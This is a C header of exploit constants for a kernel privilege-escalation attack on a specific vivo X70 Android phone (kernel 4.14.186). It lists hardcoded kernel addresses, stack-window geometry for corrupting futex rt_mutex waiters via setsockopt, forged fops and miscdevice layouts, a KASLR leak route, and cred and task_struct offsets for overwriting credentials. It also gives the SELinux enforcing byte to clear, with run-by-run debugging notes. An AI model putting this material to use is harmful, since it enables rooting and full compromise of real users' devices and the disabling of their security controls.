/* target_x70.h — X70 (PD2135, 4.14.186, MT6893) exploit geometry constants
 *
 * SOURCE OF TRUTH: X70-ANALYSIS.md §12/§13 (work repo), all values re-verified
 * in-session via IDA MCP unless marked otherwise. Zero constants inherited from
 * the 5.15 PD2241 reference — method only.
 *
 * Coordinate convention: S0 = syscall wrapper entry SP (post-pt_regs), depth
 * grows downward. Corrected 2026-09-03: q@S0-0x258, rt_waiter@S0-0x1E0
 * (the old 0x3E8/0x460 values were a frame-sum+off sign error).
 */
#ifndef TARGET_X70_H
#define TARGET_X70_H

#include <stdint.h>

/* ---- KASLR ---- */
#define KIMAGE_TEXT_BASE_STATIC 0xFFFFFF8008080000ULL /* IDA ELF VA base, static */

/* ---- futex consumer-residue geometry (S0-relative, §13.2 corrected) ---- */
/* chain: sys_futex 0xC0 + do_futex 0x260; q@do_futex xsp+0xC8; rt_waiter@+0x140 */
#define X70_Q_DEPTH        0x258   /* q(futex_q) base depth below S0, size 0x70 */
#define X70_RT_WAITER_DEPTH 0x210  /* rt_mutex_waiter base, size 0x48 (pstore
                                   * X25=pi_blocked_on proven run-5b AND run-9) */
#define X70_HB_SLOT_DEPTH  0x1E8   /* hb pointer slot (adjacent, not q domain) */

/* ---- stamp carrier: setsockopt(AF_INET6, IPPROTO_IPV6,
 *        MCAST_JOIN_SOURCE_GROUP=46) - greqs 264B copy ----
 * v6f GEOMETRY (RUN-9 FINAL 2026-09-05, device cross-validated):
 *   run-9 (v6e) pstore positional forensic — planned slot greqs+0x40 (A-8)
 *   observed at base+0x3C90 AND planned slot greqs+0x10 (rb_leftmost) at
 *   base+0x3C60: two INDEPENDENT slots both give dst = S0-0x2A0. The
 *   run-5 "S0-0x250" audit was a frame-math error (the four carrier frames
 *   sys/common/udpv6/ipv6 were accounted, then do_ipv6's STP#-0x60 was
 *   dropped); run-3/4 "S0-0x2B0" forgot +0x30 back for the in-frame greqs
 *   offset. X25 (consume waiter) = S0-0x210 confirmed 2nd consecutive run
 *   => waiter = greqs+0x90 of the TRUE landing window.
 * TRUE dst = S0-0x2A0, window greqs+0..0x107 = [S0-0x2A0, S0-0x198).
 * Waiter domain [greqs+0x90, greqs+0xD8) fully in-window (script-verified).
 * Q/hb residue domain S0-0x2A0..S0-0x218 (greqs+0x00..0x88): dead
 * post-EDEADLK, unconsumed by walk - plant fake_lock/R there. */
#define X70_GREQS_DEPTH    0x2A0
#define X70_GREQS_BYTES   264

/* v6f greqs offset -> residue VA (dst=S0-0x2A0, waiter=S0-0x210=greqs+0x90):
 *   waiter.tree_entry.parent_color @S0-0x210 -> greqs+0x90 = A-8
 *   waiter.rb_right(+0x08)          @S0-0x208 -> greqs+0x98 = R
 *   waiter.rb_left(+0x10)           @S0-0x200 -> greqs+0xA0 = 0 (leaf)
 *   waiter.pi_tree(+0x18/20/28)                 -> greqs+0xA8/0xB0/0xB8 self
 *   waiter.task(+0x30)             @S0-0x1E0 -> greqs+0xC0 = 0
 *   waiter.lock(+0x38)             @S0-0x1D8 -> greqs+0xC8 = fake_lock
 *   waiter.prio(+0x40)             @S0-0x1D0 -> greqs+0xD0 = 130
 * (waiter = futex_requeue local, pstore X25=pi_blocked_on proven run-5b+9) */
#define GREQS_TO_RT_BASE       0x90  /* waiter+0x00 parent_color = A-8 */
#define GREQS_TO_RT_RIGHT      0x98  /* waiter+0x08 rb_right = R */
#define GREQS_TO_RT_LEFT       0xA0  /* waiter+0x10 rb_left = 0 */
#define GREQS_TO_RT_PITREE     0xA8  /* waiter+0x18 (self-ref all 3) */
#define GREQS_TO_RT_TASK       0xC0  /* waiter+0x30 task = 0 */
#define GREQS_TO_RT_LOCK       0xC8  /* waiter+0x38 lock = fake_lock */
#define GREQS_TO_RT_PRIO       0xD0  /* waiter+0x40 prio = 130 */
#define GREQS_FAKE_LOCK_GREQS  0x00  /* fake rt_mutex at window head */
#define GREQS_R_GREQS          0x20  /* R slot; R+0x10 -> greqs+0x30 = 0 */

/* legacy (superseded 2026-09-05, kept for audit trail) */
#define GREQS_TO_Q_TASK_OLD 0x00
#define GREQS_TO_HB_OLD 0x48

/* ---- misc bridge (§13.4b) ---- */
#define MISC_LIST_HEAD   0xFFFFFF800A00A860ULL /* list_head; &head for empty check */
#define MISC_MTX         0xFFFFFF800A00A830ULL
#define DYNAMICMINORS   0xFFFFFF800A3F2B10ULL /* 128-bit bitmap, minor=127-bit */
#define MISC_CLASS      0xFFFFFF800A3F2B20ULL
/* vivo miscdevice: minor@0 name@8 fops@0x10 list@0x18 (gap 0x20) parent@0x28
 * this_device@0x30 groups@0x38 — offsets differ from AOSP, do not copy from source */
#define MISCDEV_OFF_FOPS   0x10
#define MISCDEV_OFF_LIST   0x18
/* vivo file_operations layout has +0x10 drift vs AOSP 4.14 (§13.4b):
 * llseek@+8 read@0x10 write@0x18 read_iter@0x20 write_iter@0x28
 * unlocked_ioctl@+0x48 compat@+0x50 mmap@+0x58 open@+0x60 release@+0x68 */
#define VIVO_FOPS_LLSEEK   0x08
#define VIVO_FOPS_READ     0x10
#define VIVO_FOPS_WRITE    0x18
#define VIVO_FOPS_IOCTL    0x48
#define VIVO_FOPS_COMPAT   0x50
#define VIVO_FOPS_MMAP     0x58
#define VIVO_FOPS_OPEN     0x60
#define VIVO_FOPS_RELEASE  0x68
#define ASHMEM_FOPS        0xFFFFFF8009403458ULL /* owner=0, llseek=ashmem_llseek */

/* ---- KASLR leak (§13.4c, perf path) ----
 * sysctl_perf_event_paranoid @ 0xFFFFFF8009F3E2AC (runtime -1 per PROJECT-SPEC)
 * sample IP/callchain are RAW in perf_prepare_sample — no sanitize on 4.14 */

/* ---- runtime-dependent (filled after KASLR leak + key observation) ----
 * q.key ptr/word/offset of the chain futex: must match the REAL key captured at
 * runtime (key.ptr = &mm or page; needs observation step on device) */

/* ---- G3 gate v1.5 (§13.22 / DESIGN v1.5, all IDA-verified 2026-09-05) ----
 * oracle: ping_group_range int[2] in .data; runtime baseline "0 2147483647".
 * ctl_table entry @0xFFFFFF800A156780: data/maxlen=8/mode=0644/
 * handler=0xFFFFFF800910AE40/extra1=extra2=0 (no clamp); located via xref of
 * procname string 0xFFFFFF8009631F4A.  World-readable, shell-verified. */
#define X70_PING_GROUP_RANGE  0xFFFFFF800A14D7DCULL  /* A: 8-byte write target */
#define X70_ORACLE_PATH       "/proc/sys/net/ipv4/ping_group_range"

/* waiter-tree stamp geometry (RUN-5 FINAL 2026-09-05, dst=S0-0x250; the
 * run-3/4 S0-0x2B0 claim was a SIGN ERROR on xsp+0x30 (0x280+0x30 vs 0x280-
 * (-0x30)): both reboot runs stamped 0x30 too deep, memset-zeroing the
 * TRUE waiter residue -> walk gate1 deref'd waiter->lock=0 -> reboot):
 *   greqs+0x70 -> waiter+0x00 parent_color = A-8 (erase parent base)
 *   greqs+0x78 -> waiter+0x08 rb_right      = R    (write VALUE; writable)
 *   greqs+0x80 -> waiter+0x10 rb_left       = 0    (leaf form)
 *   greqs+0x88/0x90/0x98 -> pi_tree self-referential (defense in depth)
 *   greqs+0xA0 -> waiter+0x30 task = 0 (detect branch does not consume)
 *   greqs+0xA8 -> waiter+0x38 lock = fake_lock (WALK GATE 1, IN WINDOW)
 *   greqs+0xB0 -> waiter+0x40 prio = 130 (IN WINDOW - stampable now; consume
 *     prio 125, 130 != 125 breaks the early-exit gate from stamp side too)
 *   family slots (do_ipv6 LDRH checks @xsp+0x38/+0xB8): greqs+0x08 =
 *     fake_lock.rb_root = 0 (low16 0 != 10 OK); greqs+0x88 = pi_tree
 *     self-ref (waiter+0x18 = S0-0x1C8; S0&0x3FFF=0x3EF0 => low16 0x3D28
 *     != 10 OK) -> both reject -99 (EADDRNOTAVAIL) right after the copy.
 * fake rt_mutex planted at WINDOW HEAD greqs+0x00 (VA = S0-0x250):
 *   +0x00 wait_lock=0 (trylock once) / +0x08 rb_root=0 / +0x10 rb_leftmost
 *   = waiter / +0x18 owner=0 (single-round walk; NOT touched by erase since
 *   erase relinks parent slot at A, insert writes rb_root+leftmost only).
 * R slot at greqs+0x20 (VA S0-0x230), dead do_futex local below q:
 *   write#2 *(R)=A-8 lands in-window; *(R+0x10)=greqs+0x30 stamped 0 so the
 *   erase successor search terminates in one step. */
#define X70_STAMP_PRIO        130   /* waiter+0x40 prio stamp value (greqs+0xB0) */
#define X70_FAKE_LOCK_GREQS   0x00  /* fake rt_mutex at window head S0-0x250 */
#define X70_R_GREQS           0x20  /* R slot S0-0x230 (R+0x10 -> greqs+0x30=0) */

/* ---- G4 root (§13.4c/§13.23, IDA re-verified 2026-09-05 session, image
 *        base 0xFFFFFF8008080000 — all values are STATIC VA, add slide) ----
 * v2.0 TWO-STAGE layout (run-6 pstore dump-corrected): T=W+0x60,
 * F=B=W+0x30, R=W+0x48. Post-consume walk writes (run-6 raw, proven):
 *   W+0x90=0, W+0x98=1, W+0xA0=0, W+0xC0=0 (cleared);
 *   W+0xA8/B0/B8 = pi_tree stamps PERSIST; W+0xC8 = fake_lock stamp
 *   PERSISTS (release slot landmine); W+0xD0=120.
 * Single-window layouts unsolvable (exhaustive audit): T=W+0x60 is the
 * only placement with open/release on walk-cleared qwords, but it puts
 * B+0x60 (binsize int) on W+0x90 which the walk clears -> write gate
 * closed. Stage-2 re-stamp (same setsockopt carrier, same dst W) fixes
 * binsize/release/poll-pi_tree hygiene. See X70-ANALYSIS.md §13.23. */
/* kernel functions (vivo fops drift +0x10 vs AOSP already known) */
#define X70_CONFIGFS_READ_FILE   0xFFFFFF800834527CULL  /* text read: needs_read_fill
                                   * int@buf+80 gate skips whole dentry chain */
#define X70_CONFIGFS_WRITE_FILE  0xFFFFFF8008345794ULL  /* bin write: byte84==0
                                   * gate, sets byte85=1, pos<0 -> -22 */
#define X70_SIMPLE_READ          0xFFFFFF80082D174CULL  /* neg ppos -> -22 */
#define X70_SIMPLE_WRITE          0xFFFFFF80082D1830ULL
/* forge window slots (greqs-offset, W = S0-0x2A0) */
/* v2.9 T RELOCATION (run-14 双污染者定案, 2026-09-06): T: W+0x60 -> W+0x50.
 * T is a POINTER VALUE — the walk reads only F.minor/F.fops/R, so
 * relocation is zero-geometry-cost. The unnamed per-op security hook
 * (W2, run-8 判别的同一匿名者) writes its frame locals on the op's OWN
 * stack: victim-side ops write the window. Observed read-path W2 write
 * set {0x7A(2B), 0x94(4B), 0xC8(8B)}; observed clean (4/4 victim ops):
 * W+0x70, 0x7C-0x80, 0x90-low32. vfs_write frame is 0x20 deeper than
 * vfs_read → write-path W2 set inferred {0x5A, 0x74, 0xA8} (3-point
 * inference, first-write target = minimal-blast-radius).
 * New T-relative slots (all verified non-conflicting with B's mutex
 * domain — 4.14 mutex fastpath touches ONLY owner@+0x00):
 *   T+0x00=W+0x50  owner == B.mutex.owner (0; try_module_get long done)
 *   T+0x08=W+0x58  llseek == mutex.wait_lock (never taken by fastpath)
 *   T+0x10=W+0x60  read == mutex.osq (untouched by fastpath; clean zone)
 *   T+0x18=W+0x68  write == mutex.wait_list.next (untouched by fastpath)
 *   T+0x20/28=W+0x70/0x78 read_iter/write_iter (only read when the
 *                  corresponding fn is NULL — never for us)
 *   T+0x48=W+0x98  ioctl — stage-2 zeroes 0x98 ✓
 *   T+0x50/0x58/0x60/0x68 = W+0xA0/0xA8/0xB0/0xB8 compat/mmap/open/
 *                  release — stage-2 zeroes 0xA8/0xB0/0xB8 ✓ (open=NULL
 *                  -> misc_open skips; release=0 -> close safe)
 * RED LINE (unchanged): never ioctl/mmap/compat the bridge fd. */
#define G4_FOPS_GREQS       0x50  /* T = W+0x50 (v2.9): read@W+0x60 clean-
                                   * zone slot (mutex osq), write@W+0x68
                                   * (mutex wait_list.next) — both outside
                                   * the observed W2 write sets */
#define G4_FORGE_GREQS      0x30  /* F = B = W+0x30 (v2.0): minor|0xFFFFFFFF
                                   * <<32 == count dual @W+0x30; fops == page
                                   * == T dual @W+0x40 (read aim = T) */
#define G4_R_GREQS          0x48  /* R = F+0x18 = forge.list; erase writes
                                   * head.next = R; stage-2 re-stamps the
                                   * A-8 here to keep the walk chain intact */
#define G4_SCRATCH_GREQS     0x90 /* write aim origin W+0x90 */
#define G4_READAIM_GREQS     0x50 /* read aim origin = T base (page==T) */
/* fake fops T slots (relative to T = W+0x60; vivo fops drift +0x10) */
#define G4_T_OFF_OWNER       0x00  /* owner=0 -> try_module_get(0)->1 */
#define G4_T_OFF_LLSEEK      0x08  /* 0: pread/pwrite skip llseek */
#define G4_T_OFF_READ        0x10  /* @W+0x70 configfs_read_file+slide */
#define G4_T_OFF_WRITE       0x18  /* @W+0x78 configfs_write_bin_file */
#define G4_T_OFF_IOCTL       0x48  /* @W+0xA8 pi_tree stamp — stage-2 zero */
#define G4_T_OFF_COMPAT      0x50  /* @W+0xB0 pi_tree stamp — stage-2 zero */
#define G4_T_OFF_MMAP        0x58  /* @W+0xB8 pi_tree stamp — stage-2 zero */
#define G4_T_OFF_OPEN        0x60  /* @W+0xC0 walk-cleared 0 -> skipped */
#define G4_T_OFF_RELEASE     0x68  /* @W+0xC8 fake_lock stamp PERSISTS
                                    * (run-6) — stage-2 MUST zero or
                                    * close(bfd)->fput->release IABTs */
/* forge miscdevice F slots (relative to F = W+0x30, vivo layout) */
#define G4_F_OFF_MINOR       0x00  /* == B+0x00 count dual-use */
#define G4_F_OFF_NAME        0x08  /* unused by misc_open */
#define G4_F_OFF_FOPS        0x10  /* == B+0x10 page dual-use (== T) */
#define G4_F_OFF_LIST        0x18  /* == R = W+0x48, misc walk origin;
                                    * erase writes A-8; stage-2 re-stamps
                                    * A-8 to keep chain mid-copy */
/* fake configfs buffer B slots (relative to B == F == W+0x30, v2.0):
 *   B+0x00 == F+0x00  count (u64) == minor|0xFFFFFFFF<<32 (dual-use)
 *   B+0x10 == F+0x10  page == fops == T (dual-use)
 *   B+0x20 -> W+0x50  mutex base (stamp 0 = unlocked, persist)
 *   B+0x50 -> W+0x80  needs_read_fill int  (persist, stamp 0)
 *   B+0x54 -> W+0x84  byte84 write gate    (persist, stamp 0)
 *   B+0x58 -> W+0x88  bin_buffer            (persist, stamp = W+0x90)
 *   B+0x60 -> W+0x90  bin size int         (WALK-CLEARED post-consume;
 *                       stage-2 re-stamps -1 to reopen write gate) */
#define G4_B_OFF_COUNT       0x00
#define G4_B_OFF_MUTEX       0x20
#define G4_B_OFF_NRF         0x50  /* needs_read_fill int (stamp: 0) */
#define G4_B_OFF_BYTE84      0x54  /* write gate byte */
#define G4_B_OFF_BYTE85      0x55  /* read-set gate byte */
#define G4_B_OFF_BINBUF      0x58  /* bin_buffer qword */
#define G4_B_OFF_BINSIZE     0x60  /* bin size int (stage-2: -1) */
#define G4_B_OFF_PAGE        0x10  /* text-read page pointer */
/* read aim = T (page==T @W+0x40 dual-use) => pread pos = target-(W+0x60);
 * write aim = bin_buffer value W+0x90 => pwrite pos = target-(W+0x90) */
/* task_struct offsets (IDA-verified this build) */
#define X70_INIT_TASK        0xFFFFFF8009F4BF00ULL
#define X70_TASKS_OFF        0x508
#define X70_COMM_OFF         0x7D8
#define X70_CRED_SLOT        0x808
/* cred layout (mainline domain order, X70 4.14.186 verified) */
#define X70_CRED_UID         0x04
#define X70_CRED_GID         0x08
#define X70_CRED_SUID        0x0C
#define X70_CRED_SGID        0x10
#define X70_CRED_EUID        0x14
#define X70_CRED_EGID        0x18
#define X70_CRED_FSUID       0x1C
#define X70_CRED_FSGID       0x20
#define X70_CRED_CAP_INH     0x28
#define X70_CRED_CAP_PER     0x30
#define X70_CRED_CAP_EFF     0x38
#define X70_CRED_CAP_BSET    0x40
#define X70_CRED_CAP_AMB     0x48
/* SELinux state (§13.4c: selinux_state runtime base; boot param copy site) */
#define X70_SELINUX_STATE     0xFFFFFF80098A6900ULL
#define X70_SELINUX_ENFORCING 0xFFFFFF80098A6901ULL /* byte; zero =>
                                   * permissive; avc_denied reads
                                   * *(byte*)(state+1) — sole runtime
                                   * gate (§13.23 verified) */

/* ---- v2.8 rq->curr task shortcut (run-13 离线审计定案, IDA session
 *        ef97b55c, __schedule decompile + sys_sched_yield 交叉印证) ----
 * task = *(uint64_t*)(runqueues_cpuN + 0xB70)  while victim is current
 * on cpuN (deterministically true DURING its own svc pread).
 *   __per_cpu_offset : unsigned long array @ 0xFFFFFF8009F3E370
 *                     (__schedule: off_FFFFFF8009F3E370[cpu])
 *   runqueues percpu : static VA 0xFFFFFF8009A51C40
 *                     (percpu base = TPIDR_EL1 + this VA; sys_sched_yield:
 *                      qword_FFFFFF8009A51C40 + TPIDR_EL1; __schedule:
 *                      same base + per_cpu_offset[cpu])
 *   rq->curr         : +0xB70 (= *(qword*)rq + 366 store, "rq->curr=next"
 *                      semantics in __schedule; +0xB58 = 363 = rq->idle) */
#define X70_PER_CPU_OFFSET   0xFFFFFF8009F3E370ULL
#define X70_RUNQUEUES_PCPU   0xFFFFFF8009A51C40ULL
#define X70_RQ_CURR_OFF      0xB70

/* ---- v2.15 f_op 归真手术 (run-20b 第14崩定案, IDA session bd784e24,
 *        2026-09-07, 全部指令级亲验 — 零常数继承纪律遵守, 本机现推) ----
 * 崩溃机制闭环: 进程退出 exit_group -> do_exit+0x3b4 -> exit_files
 *   -> put_files_struct 遍历 fd bitmap 逐个 filp_close(file):
 *   filp_close 读 f_op+0x68(flush) BLR 崩 (W+0xB8=schedule 帧残骸),
 *   幸存再 __fput 读 f_op+0x70(release) BLR 崩 (W+0xC0/task 槽残骸)。
 *   LEAK 纪律只防自己 close, 防不了内核清算。治本 = 手术把桥 fd 的
 *   file->f_op 从伪造 T(指向已死 victim 栈窗口) 改写成 null_fops:
 *   任何退出路径走 /dev/null 的真 fops, flush/release 槽全 0, 零回调
 *   零 private_data 消费 — 之后 close/exit/被杀全安全。
 * 偏移链 (exit_files/put_files_struct/misc_open/filp_close/__fput
 *         五函数反编译交叉定案):
 *   task_struct->files      @ +0x818 (exit_files: *(task+2072))
 *   files_struct->fdt       @ +0x20  (put_files_struct: *(files+32))
 *   fdtable->fd (file*[])   @ +0x08  (put_files_struct: *(fdt+3)*8)
 *   fdtable->open_fds       @ +0x18  (bitmap, 手术不需要)
 *   struct file->f_op       @ +0x28  (misc_open: *(file+40)=fops)
 *   struct file->f_count    @ +0x38  (filp_close fput 语义核对)
 *   struct file->private_data @ +0xD8 (misc_open: *(file+216)=miscdev
 *                            = W+0x30 — run-16 pstore X0 dump 实证;
 *                            手术前必须读它自证定位到的是桥 fd)
 * fops 布局勘误 (filp_close 读 +104=0x68 flush, __fput 读 +112=0x70
 * release — 旧账本把 W+0xB8 称 release 槽系误标, 那是 flush):
 *   fops->open@+0x60  flush@+0x68  release@+0x70  fasync@+0x80
 * null_fops = /dev/null 宿主 fops (kallsyms read_null 交叉, read_null
 * xref 两处 data 逐槽亲验): owner=0, llseek@0x08/noop_llseek,
 * read@0x10/read_null, write@0x18/write_null, read_iter@0x20/0x...78,
 * write_iter@0x28/0x...9c, open/flush/release/fasync/mmap/ioctl 等
 * 全 0 — close/exit 零回调, 不消费 private_data, 结构体内存
 * (0xFFFFFF931D5F8 附近) 恒驻。
 * (HANDOFF-3 §3 原案"修成真 ion fops"被本会话反证否决: kallsyms
 * ion_release@...8d7a06c 存在且真实 ion release 会消费
 * file->private_data(=栈窗口垃圾) — 换 ion fops 等于把崩溃换一种
 * 形状。null_fops 是唯一退出安全解。) */
#define X70_TASK_FILES_OFF     0x818   /* task_struct->files */
#define X70_FILES_FDT_OFF      0x20    /* files_struct->fdt */
#define X70_FDT_FD_OFF         0x08    /* fdtable->fd (file*[]) */
#define X70_FILE_FOP_OFF       0x28    /* struct file->f_op (write point) */
#define X70_FILE_FCOUNT_OFF    0x38    /* struct file->f_count (verify) */
#define X70_FILE_PRIVDATA_OFF  0xD8    /* struct file->private_data */
#define X70_NULL_FOPS          0xFFFFFF800931D5E8ULL /* static VA (+
                                              * slide at runtime) */

#endif /* TARGET_X70_H */
